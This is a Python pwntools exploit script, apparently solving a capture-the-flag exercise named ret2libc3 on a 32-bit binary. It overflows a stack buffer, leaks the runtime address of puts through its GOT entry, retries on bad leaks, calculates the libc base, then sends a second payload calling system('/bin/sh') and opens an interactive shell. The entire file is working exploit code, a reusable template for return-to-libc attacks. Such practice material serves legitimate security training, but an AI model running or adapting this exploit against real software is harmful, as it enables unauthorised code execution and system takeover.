#!/usr/bin/env python3

from pathlib import Path

from pwn import ELF, context, flat, log, process, u32

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2libc3"

OFFSET = 0x70

PUTS_PLT = 0x08048460
PUTS_GOT = 0x0804A018
START = 0x080484D0

LIBC_PATH = "/lib32/libc.so.6"
BANNER = b"Can you find it !?"
MAX_TRY = 5

context.arch = "i386"
context.log_level = "info"


def stage1_payload() -> bytes:
    return flat(b"A" * OFFSET, PUTS_PLT, START, PUTS_GOT)


def stage2_payload(system: int, binsh: int) -> bytes:
    return flat(b"A" * OFFSET, system, 0xDEADBEEF, binsh)


def leak_puts(libc: ELF):
    """跑第一阶段并返回 (仍在运行的进程, puts 的真实地址)。"""
    page_off = libc.symbols["puts"] & 0xFFF

    for attempt in range(1, MAX_TRY + 1):
        p = process(str(BIN))
        p.recvuntil(BANNER)
        p.sendline(stage1_payload())

        raw = p.recv(4)
        if len(raw) != 4:
            log.warning("第 %d 次泄漏只收到 %d 字节，重试", attempt, len(raw))
            p.close()
            continue

        leak = u32(raw)
        p.recvline(timeout=2)          # 吃掉 puts 补的换行
        if leak & 0xFFF != page_off or leak < 0x10000000:
            log.warning("第 %d 次泄漏异常（%#x），重试", attempt, leak)
            p.close()
            continue
        return p, leak

    raise RuntimeError("libc 泄漏连续失败，检查 /proc/sys/kernel/randomize_va_space")


def main() -> None:
    libc = ELF(LIBC_PATH, checksec=False)

    p, leak = leak_puts(libc)
    libc_base = leak - libc.symbols["puts"]
    system = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh"))
    log.success("puts=%#x  libc_base=%#x  system=%#x  binsh=%#x",
                leak, libc_base, system, binsh)

    p.recvuntil(BANNER)               # _start 重新跑回 main 的提示
    p.sendline(stage2_payload(system, binsh))
    p.interactive()


if __name__ == "__main__":
    main()
